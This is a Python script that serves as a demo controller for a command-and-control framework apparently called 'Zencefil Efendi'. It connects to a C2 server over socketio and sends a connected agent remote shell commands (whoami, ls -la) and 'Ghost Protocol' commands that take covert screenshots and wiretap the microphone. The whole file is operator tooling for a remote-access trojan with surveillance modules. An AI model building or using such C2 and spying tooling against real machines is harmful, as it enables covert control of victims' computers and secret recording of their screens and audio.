import time
import socket
import sys

# ZENCEFIL EFENDI - DEMO CONTROLLER
# Connects to the agent via TCP (simulating C2 commands) or uses the existing established connection?
# Wait, the agent connects OUT to the C2 server. 
# We need to simulate the C2 server Sending commands to the connected agent.
# But zweb.py is the C2 server now. 
# So we need to inject commands INTO zweb.py to send to the agent!
# zweb.py exposes a WebSocket interface for the frontend.
# We can use a python socketio client to connect to zweb.py and issue commands!

import socketio

sio = socketio.Client()
TARGET_IP = '127.0.0.1' # Local agent

@sio.event
def connect():
    print("[DEMO] Connected to C2 Server (zweb.py)")
    run_demo()

def run_demo():
    print(f"[DEMO] Targeting Agent: {TARGET_IP}")
    time.sleep(2)
    
    # 1. Shell Command: whoami
    print("[DEMO] Sending: whoami")
    sio.emit('send_command', {'target_ip': TARGET_IP, 'command': 'whoami'})
    time.sleep(3)
    
    # 2. Shell Command: ls
    print("[DEMO] Sending: ls -la")
    sio.emit('send_command', {'target_ip': TARGET_IP, 'command': 'ls -la'})
    time.sleep(3)
    
    # 3. Ghost Protocol: Screenshot
    print("[DEMO] Triggering Ghost Protocol: SCREENSHOT")
    sio.emit('send_command', {'target_ip': TARGET_IP, 'command': 'ghost screenshot_module.py'})
    time.sleep(5)
    
    # 4. Ghost Protocol: Wiretap
    # Note: This might fail if no mic, but we try
    print("[DEMO] Triggering Ghost Protocol: WIRETAP")
    sio.emit('send_command', {'target_ip': TARGET_IP, 'command': 'ghost ghost_audio.py'})
    time.sleep(5)

    print("[DEMO] Demonstration Complete. Check the Dashboard!")
    sio.disconnect()
    sys.exit()

if __name__ == '__main__':
    try:
        sio.connect('http://localhost:5000')
        sio.wait()
    except Exception as e:
        print(f"[!] Connect Error: {e}")
